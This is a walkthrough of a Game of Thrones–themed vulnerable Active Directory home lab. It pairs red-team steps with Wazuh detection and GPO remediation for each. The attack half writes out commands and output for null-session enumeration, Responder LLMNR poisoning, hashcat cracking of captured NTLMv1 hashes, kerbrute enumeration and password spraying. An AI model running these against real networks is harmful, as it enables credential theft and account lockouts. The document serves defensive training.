---
layout: post
title: "GOAD-Light: A Game of Thrones themed vulnerable AD lab"
tags: AD 
platform: "https://orange-cyberdefense.github.io/GOAD/"
difficulty: "Easy"
---

## Summary

GOAD-Light is a set of 3 VMs (2 DCs and a Windows Server) with a full AD environment populated with users and OUs named after popular Game of Thrones characters and places. With this lab, I was able to practice offensive techniques beginning with user enumeration, all the way up to full domain compromise. This post covers the attack path from the red team side, then the same activity from the blue team side: what it looks like in logs, how to detect it, and how to prevent it.

**Scope:** The 3 VMs were setup in my own home lab on virtualbox, and attacked with a Kali Linux virtual machine. No real systems were tested.

<!--red-->

## 1. Recon

First we started off with an nmap scan to check for open ports, as well as crackmapexec over smb to enumerate domain and host information.

```bash
nmap -sC -sV -oN scan.txt 192.168.56.1/24

netexec smb 192.168.56.10 192.168.56.11
                                       
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
```

The first host (192.168.56.10) in our scans reveals ports for SMB, LDAP, Kerberos, DNS, RDP, and WinRM. Standard stuff for a Domain Controller. We also get the DC computer name KINGSLANDING on the Domain sevenkingdoms.local. 

The second host (192.168.56.11) has the same ports and also appears to be a second Domain Controller with the computer name WINTERFELL in another domain in the forest; north.sevenkingdoms.local

Host number 3's scans (192.168.56.22) show a Microsoft SQL Server with port 1433, SMB on 445, RDP on 3389, and WinRM on 5985. Interestingly enough, port 80 is also open, and reveals a site to upload files.

## 2. User Enumeration

**Null SMB Sessions**

From our netexec scans we immediately see that Null Sessions are enabled. This provides a direct opportunity to enumerate users, groups, password policies, etc. 

```bash
netexec smb 192.168.56.10 192.168.56.11 --users
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       -Username-                    -Last PW Set-       -BadPW- -Description-                                    
SMB         192.168.56.11   445    WINTERFELL       Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         192.168.56.11   445    WINTERFELL       arya.stark                    2026-11-18 19:03:37 0       Arya Stark 
SMB         192.168.56.11   445    WINTERFELL       sansa.stark                   2026-11-18 19:06:38 0       Sansa Stark 
SMB         192.168.56.11   445    WINTERFELL       brandon.stark                 2026-11-18 19:06:41 0       Brandon Stark 
SMB         192.168.56.11   445    WINTERFELL       rickon.stark                  2026-11-18 19:06:43 0       Rickon Stark 
SMB         192.168.56.11   445    WINTERFELL       hodor                         2026-11-18 19:07:19 0       Brainless Giant 
SMB         192.168.56.11   445    WINTERFELL       jon.snow                      2026-11-18 19:07:04 0       Jon Snow 
SMB         192.168.56.11   445    WINTERFELL       samwell.tarly                 2026-11-18 19:07:06 0       Samwell Tarly (Password : <PASSWORD>) 
SMB         192.168.56.11   445    WINTERFELL       jeor.mormont                  2026-11-18 19:07:09 0       Jeor Mormont 
SMB         192.168.56.11   445    WINTERFELL       sql_svc                       2026-11-18 19:07:11 0       sql service 
SMB         192.168.56.11   445    WINTERFELL       [*] Enumerated 10 local users: NORTH

```

This yielded 10 valid users for the north.sevenkingdoms.local domain, as well as a password in the description field for samwell.tarly. We'll see what he can do later.

**LLMNR Poisoning**

Another tactic we can try to find user credentials is LLMNR Poisoning with Responder. When a Windows machine can't resolve a name through DNS, it falls back to broadcasting across the local network over LLMNR. First host to reply wins!
An attacker on the subnet can intercept this request and reply "that's me!", resulting in the victim attempting to authenticate to our machine, handing over a NetNTLM challenge-response for the user's credentials.

```bash
sudo responder -I eth0 -v

[SMB] NTLMv1-SSP Client   : fe80::2c7f:e16f:1fea:6ce8
[SMB] NTLMv1-SSP Username : NORTH\eddard.stark
[SMB] NTLMv1-SSP Hash     : eddard.stark::NORTH:A60E568C7D65369900000000000000000000000000000000:<REDACTED HASH>:713169a4a64c9deb                                                                                                                                                            
[SMB] NTLMv1-SSP Client   : fe80::2c7f:e16f:1fea:6ce8
[SMB] NTLMv1-SSP Username : NORTH\robb.stark
[SMB] NTLMv1-SSP Hash     : robb.stark::NORTH:9255DF1418DA162600000000000000000000000000000000:<REDACTED HASH>:76b110d56ef1020e
```

We catch 2 hashes for users robb.stark and eddard.stark and are able to crack one with hashcat using the popular rockyou.txt wordlist and mode 5500 for NetNTLMv1.

```bash
└─$ hashcat -m 5500 --force -a 0 responder.hashes /usr/share/wordlists/rockyou.txt --show
robb.stark::NORTH:7e42a11a5f179f4200000000000000000000000000000000:<REDACTED HASH>:374ec9071a711d7e:<PASSWORD>
```
The hash for eddard.stark could not be cracked with this wordlist. We could always try others but the hash itself is good enough to be used for Pass-The-Hash attacks as well.

**Username and Password Brute Forcing**

Valid users can be enumerated by brute forcing with wordlists. An attacker could use OSINT and other public company information (LinkedIn profiles, etc) to build a wordlist like this and spray it against the organization. To use this technique as an example, we can create a wordlist using Game of Thrones characters. We know from the previous enumeration methods that the syntax for this domain is firstname.lastname, but normally an attacker would have to create several permutations to test for what the syntax actually is.

```bash
└─$ cat userspray.txt 
robert.baratheon
tyrion.lannister
cersei.lannister
catelyn.stark
jaime.lannister
daenerys.targaryen
viserys.targaryen
jon.snow
robb.stark
sansa.stark
arya.stark
...
```
Using kerbrute, we were able to test the wordlist, and find 9 usernames for north.sevenkingdoms.local, and 7 usernames for sevenkingdoms.local. We can add these to a 'valid users' text file and move forward to password brute forcing. It is important to be cautious with brute forcing without knowing the domain's password policy, as there is the risk of locking out accounts and alerting the security team to your presence.

```bash
$ kerbrute userenum -d north.sevenkingdoms.local --dc 192.168.56.11 userspray.txt 

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 12/08/26 - Ronnie Flathers @ropnop

2026/12/08 11:10:52 >  Using KDC(s):
2026/12/08 11:10:52 >   192.168.56.11:88

2026/12/08 11:10:52 >  [+] VALID USERNAME:       jon.snow@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       robb.stark@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       catelyn.stark@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       arya.stark@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       jeor.mormont@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       sansa.stark@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       rickon.stark@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       samwell.tarly@north.sevenkingdoms.local
2026/12/08 11:10:52 >  [+] VALID USERNAME:       hodor@north.sevenkingdoms.local
2026/12/08 11:10:52 >  Done! Tested 79 usernames (9 valid) in 0.082 seconds

$ kerbrute userenum -d sevenkingdoms.local --dc 192.168.56.10 userspray.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 12/08/26 - Ronnie Flathers @ropnop

2026/12/08 11:11:27 >  Using KDC(s):
2026/12/08 11:11:27 >   192.168.56.10:88

2026/12/08 11:11:27 >  [+] VALID USERNAME:       cersei.lannister@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       jaime.lannister@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       robert.baratheon@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       joffrey.baratheon@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       renly.baratheon@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       tywin.lannister@sevenkingdoms.local
2026/12/08 11:11:27 >  [+] VALID USERNAME:       stannis.baratheon@sevenkingdoms.local
2026/12/08 11:11:27 >  Done! Tested 79 usernames (7 valid) in 0.021 seconds
```
With a valid username list, an attacker can attempt to password spray. It is ideal to get the password policy before this, but valid credentials are needed. Here is an example attempt at using the valid username list, and attempting to find a simple password of someone's first name.

```bash
$ netexec smb targets.txt -u valid_users.txt -p firstnames.txt

...
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\jon.snow:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\robb.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\catelyn.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\arya.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\jeor.mormont:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\sansa.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\rickon.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\samwell.tarly:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\eddard.stark:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\sql_svc:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\hodor:jon STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\cersei.lannister:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\jaime.lannister:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\robert.baratheon:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\joffrey.baratheon:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\renly.baratheon:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\twin.lannister:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\stannis.baratheon:jon STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\Administrator:lyanna STATUS_LOGON_FAILURE 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\jon.snow:lyanna STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\robb.stark:lyanna STATUS_ACCOUNT_LOCKED_OUT 
SMB         192.168.56.11   445    WINTERFELL       [-] north.sevenkingdoms.local\catelyn.stark:lyanna STATUS_ACCOUNT_LOCKED_OUT 
 
...

```



## Privilege escalation

<!--blue-->

## What defenders would see

## 1 . Detecting Null SMB Sessions

The null session enumeration against `winterfell` showed up in Wazuh as a successful anonymous network logon (Windows Event ID 4624, logon type 3) from the attacker box, `192.168.56.104`. The rule fired 26 times, which fits NetExec opening a fresh session for each query. The alert is easy to dismiss because the rule description says "possible pass-the-hash." No hash was used here. The attacker authenticated with no credentials at all, and that is the real problem.

**Remediation**
**GPO:** Computer Configuration > Windows Settings > Security Settings > Local Policies > Security Options

| Policy | Setting |
|---|---|
| Network access: Do not allow anonymous enumeration of SAM accounts | Enabled |
| Network access: Do not allow anonymous enumeration of SAM accounts and shares | Enabled |
| Network access: Let Everyone permissions apply to anonymous users | Disabled |
| Network access: Restrict anonymous access to Named Pipes and Shares | Enabled |
| Network access: Named Pipes that can be accessed anonymously | *(empty)* |
| Network access: Shares that can be accessed anonymously | *(empty)* |

**MITRE ATT&CK Mapping**

T1550.002 (Pass the Hash), T1078.002 (Domain Accounts)
Notes: Wazuh matched on NTLM plus a network logon, which is the pattern a pass-the-hash rule looks for. An anonymous logon matches it too, so the MITRE mapping here is a false lead. The rule still did its job by surfacing the activity, but an analyst has to read the account name before trusting the label.

## 2. LLMNR Poisoning

Running Responder (`sudo responder -I eth1 -v`) captured NTLMv1 hashes for two domain users, `NORTH\eddard.stark` and `NORTH\robb.stark`, after winterfell broadcast lookups for names that don't exist (`Bravos` and `Meren`) and the attacker answered them. 

**Remediation**
Responder works because Windows falls back to broadcast name resolution when DNS fails. Turn all three fallbacks off.

**LLMNR.** GPO: Computer Configuration > Administrative Templates > Network > DNS Client > *Turn off multicast name resolution* = Enabled.

```powershell
New-Item "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" -Force | Out-Null
Set-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" -Name EnableMulticast -Value 0 -Type DWord
```

**mDNS.** Responder answered `Meren.local` and `Bravos.local`, so this one matters too:

```powershell
Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters" -Name EnableMDNS -Value 0 -Type DWord
```

**NBT-NS.** There is no single GPO for this. Set it on every adapter with a startup script, or push it with a DHCP option:

```powershell
Get-ChildItem "HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces" |
  ForEach-Object { Set-ItemProperty -Path $_.PSPath -Name NetbiosOptions -Value 2 }
```

**WPAD.** Responder can also answer proxy auto-discovery requests. Disable the *WinHTTP Web Proxy Auto-Discovery Service* where it isn't needed, and create a `wpad` DNS record pointing to a null address so the name can't be claimed by an attacker.

## 3. NTLMv1 and weak authentication

Both LLMNR captures used NTLMv1 challenge-response, which can be cracked far faster than NTLMv2. In some setups the NTLMv1 hash can even be converted into a usable credential without cracking it at all.

1. **Audit first.** Enable *Network security: Restrict NTLM: Audit NTLM authentication in this domain* and review the `Microsoft-Windows-NTLM/Operational` log for a few weeks to find anything still depending on NTLMv1.
2. **Then enforce.** GPO: *Network security: LAN Manager authentication level* = **Send NTLMv2 response only. Refuse LM & NTLM**, which is `LmCompatibilityLevel` = 5. Also set *Network security: Do not store LAN Manager hash value on next password change* to Enabled.
3. **Longer term,** work toward restricting NTLM entirely in favor of Kerberos.

## 4. Detecting Brute Force Attacks

Brute forcing is guessing credentials until one works. An attacker takes a list of valid usernames and tries passwords against each of them, here a list of first names, over SMB. Every wrong guess is logged by the target, so brute forcing is noisy, and the defender's job is to notice the pattern and make the guessing too slow or too costly to finish. In this lab the run (`netexec smb targets.txt -u valid_users.txt -p firstnames.txt`) produced a burst of failed logons on both domain controllers and locked out the account `hodor` (and several others).

### Detection

Many Wazuh alerts fired, each built on a different Windows event. Here are some examples:

| | Failed logons | Account lockout |
|---|---|---|
| Host | kingslanding | winterfell |
| Wazuh rule | 60204, level 10 | 60115, level 9 |
| Description | Multiple Windows logon failures | User account locked out (multiple login errors) |
| Windows event | **4625**, an account failed to log on | **4740**, a user account was locked out |
| Account | `catelyn.stark` (also any others in the attacker's wordlist) | `hodor` |
| Source | `192.168.56.104`, logon type 3 (network), NTLM | Not in the event, correlate with 4625 |
| MITRE ATT&CK | T1110 Brute Force (Credential Access) | T1110 Brute Force, T1531 Account Access Removal (Impact) |

**Event 4625** is logged on the machine being accessed for every failed logon. The fields that matter are the account name, the source address, and the status codes:

- `0xC000006D` is the generic "logon failed" status.
- The sub status says why. `0xC000006A` means the user exists but the password was wrong. `0xC0000064` means the username doesn't exist. `0xC0000234` means the account is locked out.

**Rule 60204** is a correlation rule: it fires when several 4625 events occur within a time window. This alert shows `frequency: 8` and has fired 281 times, which is a lot of failed logons in a short period.

**Event 4740** is logged on the domain controller when an account reaches the lockout threshold. Note that the subject is the DC's own machine account (`WINTERFELL$`), and the caller computer name field is empty here, so the event alone doesn't tell you where the guesses came from. To find the source, pull the 4625 events for `hodor` just before the lockout and read the source address.

**MITRE.** Wazuh tags both alerts with the parent technique T1110. This activity is closest to the sub-technique T1110.001 (Password Guessing), or T1110.003 (Password Spraying) if a single password is tried across many accounts. The lockout rule also adds T1531 (Account Access Removal), because lockouts can be used to deny access. Here the lockout was a side effect of the guessing, not the goal, so treat T1531 as a loose fit.

### Prevention and Remediation
Brute forcing is limited by your password and lockout policy. Check these first.
**Where to look**

- **GUI.** Open Group Policy Management, edit the **Default Domain Policy**, then go to *Computer Configuration > Policies > Windows Settings > Security Settings > Account Policies*. The settings are under **Password Policy** and **Account Lockout Policy**. These must be set at the domain level to apply to domain accounts, since policies set on an OU or a member server don't govern them.
- **PowerShell.**

```powershell
# Effective domain-wide policy
Get-ADDefaultDomainPasswordPolicy

# Quick view from any domain-joined machine
net accounts /domain

# Fine-grained policies that override the domain default
Get-ADFineGrainedPasswordPolicy -Filter *

# The policy that actually applies to one account
Get-ADUserResultantPasswordPolicy -Identity hodor
```
**What to set**

| Setting | Why it matters |
|---|---|
| Account lockout threshold | Caps the number of guesses per account. Many baselines use roughly 5 to 10 attempts. |
| Account lockout duration | How long the account stays locked. Around 15 to 30 minutes slows an attacker without a help desk call for every typo. |
| Reset account lockout counter after | The window in which failures are counted. A longer window stops slow, spread-out guessing. |
| Minimum password length | Length does more than complexity. 12 characters or more is a good target. |
| Banned or breached passwords | Stops the passwords attackers try first, like first names. Microsoft Entra Password Protection can enforce a banned list on-premises. |

Current NIST guidance (SP 800-63B) favors length and checking against known-bad passwords over forced periodic rotation and complexity rules.


<!--end-->

## References

- [TOOL OR DOCUMENTATION LINK]
- [ANOTHER HELPFUL RESOURCE]
